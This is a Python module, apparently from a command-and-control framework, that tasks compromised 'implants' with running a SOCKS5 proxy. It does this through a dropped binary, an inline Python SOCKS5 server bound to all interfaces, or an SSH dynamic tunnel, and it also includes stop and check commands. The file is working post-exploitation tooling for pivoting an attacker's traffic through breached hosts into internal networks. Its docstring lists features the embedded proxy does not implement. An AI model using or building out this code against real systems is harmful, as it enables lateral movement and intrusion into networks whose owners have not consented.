"""
SOCKS5 Proxy — SOCKS5 proxy through implant
"""

import time
import socket
import struct
import threading
import logging
from typing import Dict, List, Optional, Any, Tuple

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db, pivot_manager


class SOCKS5Proxy:
    """
    SOCKS5 proxy module
    
    Methods:
    - Start SOCKS5 proxy on implant
    - SOCKS5 authentication
    - SOCKS5 command handling
    - UDP ASSOCIATE
    - BIND
    - CONNECT
    """
    
    # SOCKS5 constants
    SOCKS5_VERSION = 0x05
    SOCKS5_AUTH_NONE = 0x00
    SOCKS5_AUTH_GSSAPI = 0x01
    SOCKS5_AUTH_PASSWORD = 0x02
    SOCKS5_CMD_CONNECT = 0x01
    SOCKS5_CMD_BIND = 0x02
    SOCKS5_CMD_UDP = 0x03
    SOCKS5_ATYP_IPV4 = 0x01
    SOCKS5_ATYP_DOMAIN = 0x03
    SOCKS5_ATYP_IPV6 = 0x04
    SOCKS5_REP_SUCCESS = 0x00
    SOCKS5_REP_GENERAL = 0x01
    SOCKS5_REP_NOT_ALLOWED = 0x02
    SOCKS5_REP_NET_UNREACHABLE = 0x03
    SOCKS5_REP_HOST_UNREACHABLE = 0x04
    SOCKS5_REP_CONN_REFUSED = 0x05
    SOCKS5_REP_TTL_EXPIRED = 0x06
    SOCKS5_REP_CMD_NOT_SUPPORTED = 0x07
    SOCKS5_REP_ADDR_NOT_SUPPORTED = 0x08
    
    @staticmethod
    def start(implant_id: str, port: int = 1080, auth: bool = False,
              username: str = "", password: str = "") -> Optional[int]:
        """
        Start SOCKS5 proxy on implant
        
        Args:
            implant_id: Beacon ID
            port: Local port
            auth: Enable authentication
            username: Username for auth
            password: Password for auth
            
        Returns:
            Task ID or None
        """
        cmd = f"socks5_proxy.exe --port {port}"
        if auth:
            cmd += f" --auth --username {username} --password {password}"
        
        task_id = manager.add_task(implant_id, cmd)
        if task_id:
            pivot_manager.create_socks(implant_id, port)
        
        return task_id
    
    @staticmethod
    def start_linux(implant_id: str, port: int = 1080, auth: bool = False,
                    username: str = "", password: str = "") -> Optional[int]:
        """
        Start SOCKS5 proxy on Linux implant
        
        Args:
            implant_id: Beacon ID
            port: Local port
            auth: Enable authentication
            username: Username for auth
            password: Password for auth
            
        Returns:
            Task ID or None
        """
        cmd = f"socks5_proxy --port {port}"
        if auth:
            cmd += f" --auth --username {username} --password {password}"
        
        task_id = manager.add_task(implant_id, cmd)
        if task_id:
            pivot_manager.create_socks(implant_id, port)
        
        return task_id
    
    @staticmethod
    def start_python(implant_id: str, port: int = 1080) -> Optional[int]:
        """
        Start SOCKS5 proxy using Python on implant
        
        Args:
            implant_id: Beacon ID
            port: Local port
            
        Returns:
            Task ID or None
        """
        script = f"""
import socket
import threading
import struct

PORT = {port}

def handle_client(client_sock):
    try:
        # SOCKS5 handshake
        data = client_sock.recv(1024)
        if not data or data[0] != 0x05:
            client_sock.close()
            return
        
        # Send auth method (none)
        client_sock.send(b'\\x05\\x00')
        
        # Get request
        data = client_sock.recv(1024)
        if len(data) < 10:
            client_sock.close()
            return
        
        cmd = data[1]
        atype = data[3]
        
        if atype == 0x01:  # IPv4
            addr = socket.inet_ntoa(data[4:8])
            port = struct.unpack('>H', data[8:10])[0]
        else:
            client_sock.close()
            return
        
        # Connect to target
        target_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        target_sock.connect((addr, port))
        
        # Send success response
        client_sock.send(b'\\x05\\x00\\x00\\x01' + socket.inet_aton('0.0.0.0') + struct.pack('>H', 0))
        
        # Proxy data
        def forward(src, dst):
            while True:
                data = src.recv(4096)
                if not data:
                    break
                dst.send(data)
            src.close()
            dst.close()
        
        threading.Thread(target=forward, args=(client_sock, target_sock)).start()
        threading.Thread(target=forward, args=(target_sock, client_sock)).start()
        
    except Exception:
        client_sock.close()

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(('0.0.0.0', PORT))
sock.listen(5)

while True:
    client, addr = sock.accept()
    threading.Thread(target=handle_client, args=(client,)).start()
"""
        return manager.add_task(
            implant_id,
            f'python3 -c "{script}"'
        )
    
    @staticmethod
    def stop(implant_id: str, port: int = 1080) -> Optional[int]:
        """
        Stop SOCKS5 proxy on implant
        
        Args:
            implant_id: Beacon ID
            port: Local port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'taskkill /F /IM socks5_proxy.exe 2>nul || pkill -f socks5_proxy'
        )
    
    @staticmethod
    def check(implant_id: str, port: int = 1080) -> Optional[int]:
        """
        Check if SOCKS5 proxy is running
        
        Args:
            implant_id: Beacon ID
            port: Local port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'netstat -an | findstr ":{port}" || ss -tlnp | grep ":{port}"'
        )
    
    @staticmethod
    def create_ssh_tunnel(implant_id: str, remote_host: str, remote_port: int,
                          local_port: int = 1080) -> Optional[int]:
        """
        Create SSH tunnel as SOCKS5 proxy
        
        Args:
            implant_id: Beacon ID
            remote_host: Remote SSH host
            remote_port: Remote SSH port
            local_port: Local SOCKS5 port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'ssh -D {local_port} -N -f {remote_host} -p {remote_port}'
        )
    
    @staticmethod
    def parse_socks_response(data: bytes) -> Dict[str, Any]:
        """
        Parse SOCKS5 response
        
        Args:
            data: Response data
            
        Returns:
            Parsed response dictionary
        """
        if len(data) < 4:
            return {"error": "Invalid response"}
        
        version = data[0]
        rep = data[1]
        atype = data[3]
        
        if version != 0x05:
            return {"error": f"Invalid version: {version}"}
        
        result = {
            "version": version,
            "rep": rep,
            "rep_message": SOCKS5Proxy._get_rep_message(rep)
        }
        
        if atype == SOCKS5Proxy.SOCKS5_ATYP_IPV4:
            addr = socket.inet_ntoa(data[4:8])
            port = struct.unpack('>H', data[8:10])[0]
            result["address_type"] = "IPv4"
            result["address"] = addr
            result["port"] = port
        elif atype == SOCKS5Proxy.SOCKS5_ATYP_DOMAIN:
            domain_len = data[4]
            domain = data[5:5+domain_len].decode()
            port = struct.unpack('>H', data[5+domain_len:7+domain_len])[0]
            result["address_type"] = "Domain"
            result["address"] = domain
            result["port"] = port
        elif atype == SOCKS5Proxy.SOCKS5_ATYP_IPV6:
            addr = socket.inet_ntop(socket.AF_INET6, data[4:20])
            port = struct.unpack('>H', data[20:22])[0]
            result["address_type"] = "IPv6"
            result["address"] = addr
            result["port"] = port
        
        return result
    
    @staticmethod
    def _get_rep_message(rep: int) -> str:
        """Get SOCKS5 response message"""
        messages = {
            0x00: "Success",
            0x01: "General failure",
            0x02: "Connection not allowed",
            0x03: "Network unreachable",
            0x04: "Host unreachable",
            0x05: "Connection refused",
            0x06: "TTL expired",
            0x07: "Command not supported",
            0x08: "Address type not supported"
        }
        return messages.get(rep, f"Unknown error: {rep}")
